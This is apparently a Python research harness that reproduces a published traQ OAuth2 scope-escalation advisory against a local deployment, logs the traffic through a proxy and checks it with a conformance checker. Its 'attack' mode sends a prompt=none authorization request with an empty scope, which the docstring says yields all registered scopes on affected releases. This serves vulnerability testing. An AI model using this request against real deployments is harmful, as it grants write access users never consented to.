#!/usr/bin/env python3
"""One run of the traQ prompt=none scope-escalation case (GHSA-8cfq-jgf7-8m27 / CVE-2026-63198, req I20).
Deployment: official ghcr.io/traptitech/traq image + MariaDB. One public OAuth2 client registered with scopes
[read, write]; the user has a PRIOR partial consent to scope 'read' only (a token issued for scope read).
Recorded: the authorization request -> User-Agent listener; the token request -> Client listener.
conforming: prompt=none with scope=read (within the prior consent); token scope == requested, response omits
scope (I20 not evaluable, no violation).
attack (the advisory): prompt=none with an empty scope; the affected release expands to all registered scopes
(read write) and issues them, the fixed release answers consent_required.
usage: run_traq.py <jar> <model.json> <label> <port> <mode> <n> <session> <client_id>"""
import json, os, re, socket, subprocess, sys, time
import urllib.error, urllib.parse, urllib.request
HERE = os.path.dirname(os.path.abspath(__file__))
UA, CL = 13122, 13123
REDIRECT = "http://localhost:13111/cb"


class NoRedirect(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, *a, **k):
        return None


def op(port):
    return urllib.request.build_opener(urllib.request.ProxyHandler({"http": f"http://127.0.0.1:{port}"}), NoRedirect())


def call(o, url, data=None, headers=None):
    r = urllib.request.Request(url, data=data, headers=headers or {}, method="POST" if data is not None else "GET")
    try:
        x = o.open(r, timeout=30); return x.status, x.headers, x.read().decode("utf8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.headers, e.read().decode("utf8", "replace")


def config(port):
    base = f"localhost:{port}"
    form = ["application/x-www-form-urlencoded"]
    return {"protocol": "OIDC", "sessionId": "heavy2-traq", "webapp": "", "eventLog": "events.jsonl",
            "keepAnomalous": True, "defaultSource": "User-Agent", "listeners": {str(UA): "User-Agent", str(CL): "Client"},
            "endpoints": [{"actor": "AS", "host": base, "path": "/api/v3/oauth2/authorize", "methods": ["GET", "POST"]},
                          {"actor": "AS", "host": base, "path": "/api/v3/oauth2/token", "methods": ["POST"], "contentTypes": form}],
            "labels": [{"label": "AuthRequest", "generic": "Request", "path": "/api/v3/oauth2/authorize",
                        "mandatoryParams": ["response_type", "client_id", "redirect_uri"]},
                       {"label": "AuthResponse", "generic": "Response", "path": "/api/v3/oauth2/authorize", "requiredParams": ["Location"]},
                       {"label": "TokenRequest", "generic": "Request", "path": "/api/v3/oauth2/token", "mandatoryParams": ["grant_type"]},
                       {"label": "TokenResponse", "generic": "Response", "path": "/api/v3/oauth2/token", "mandatoryParams": ["access_token"]}],
            "redact": ["code", "access_token", "id_token", "refresh_token", "client_secret", "token"],
            "metadata": ["response_type", "client_id", "redirect_uri", "scope", "state", "code", "grant_type", "prompt",
                         "access_token", "refresh_token", "token_type", "error", "error_description", "Location"]}


def port_open(port):
    s = socket.socket(); s.settimeout(0.3)
    try:
        s.connect(("127.0.0.1", port)); return True
    except OSError:
        return False
    finally:
        s.close()


def flow(port, sess, cid, mode):
    base = f"http://localhost:{port}"
    scope = "read" if mode == "conforming" else ""
    query = {"client_id": cid, "response_type": "code", "redirect_uri": REDIRECT, "prompt": "none", "scope": scope}
    # traQ binds the authorization parameters from the query on a GET (its POST reads the form body only)
    st, h, _ = call(op(UA), base + "/api/v3/oauth2/authorize?" + urllib.parse.urlencode(query),
                    None, {"Cookie": "r_session=" + sess})
    loc = h.get("Location", "")
    m = re.search(r"[?&]code=([^&]+)", loc)
    err = re.search(r"[?&]error=([^&]+)", loc)
    steps = [["authorize", st, "code" if m else ("error:" + err.group(1) if err else "no_code")]]
    if not m:
        return {"mode": mode, "steps": steps}
    code = urllib.parse.unquote(m.group(1))
    tf = {"grant_type": "authorization_code", "code": code, "redirect_uri": REDIRECT, "client_id": cid}
    st, _, b = call(op(CL), base + "/api/v3/oauth2/token",
                    urllib.parse.urlencode(tf).encode(), {"Content-Type": "application/x-www-form-urlencoded"})
    try:
        j = json.loads(b); sc = j.get("scope", ""); e2 = j.get("error", "")
    except ValueError:
        sc, e2 = "", ""
    steps.append(["token", st, "token_issued" if '"access_token"' in b else "no_token", sc, e2])
    return {"mode": mode, "steps": steps}


def main():
    jar, model, label, port, mode, n, sess, cid = sys.argv[1:9]
    jar = os.path.abspath(jar); model = os.path.abspath(model)
    run = os.path.join(HERE, "runs", f"{label}-{mode}-{n}")
    os.makedirs(run, exist_ok=True)
    json.dump(config(int(port)), open(os.path.join(run, "config.json"), "w"), indent=1)
    log = open(os.path.join(run, "proxy.log"), "w")
    proxy = subprocess.Popen(["java", "-cp", jar, "eu.fbk.msclogger.StandaloneProxy", "config.json"], cwd=run, stdout=log, stderr=subprocess.STDOUT)
    try:
        for _ in range(150):
            if port_open(UA) and port_open(CL):
                break
            time.sleep(0.1)
        else:
            raise SystemExit("proxy did not start")
        summary = flow(int(port), sess, cid, mode)
        json.dump(summary, open(os.path.join(run, "driver-summary.json"), "w"))
        time.sleep(1.0)
    finally:
        proxy.terminate(); proxy.wait(timeout=20); log.close()
    subprocess.run(["java", "-cp", jar, "eu.fbk.msclogger.conformance.Checker", model, "events.jsonl", "--json", "checker-report.json"],
                   cwd=run, stdout=subprocess.DEVNULL, stderr=subprocess.STDOUT)
    rep = json.load(open(os.path.join(run, "checker-report.json")))[0]
    print(os.path.basename(run), summary["steps"][-1], sorted({v["code"] for v in rep.get("violations", [])}),
          {c["id"]: c["status"] for c in rep["constraints"] if c["id"] in ("I20",)}, flush=True)


if __name__ == "__main__":
    main()
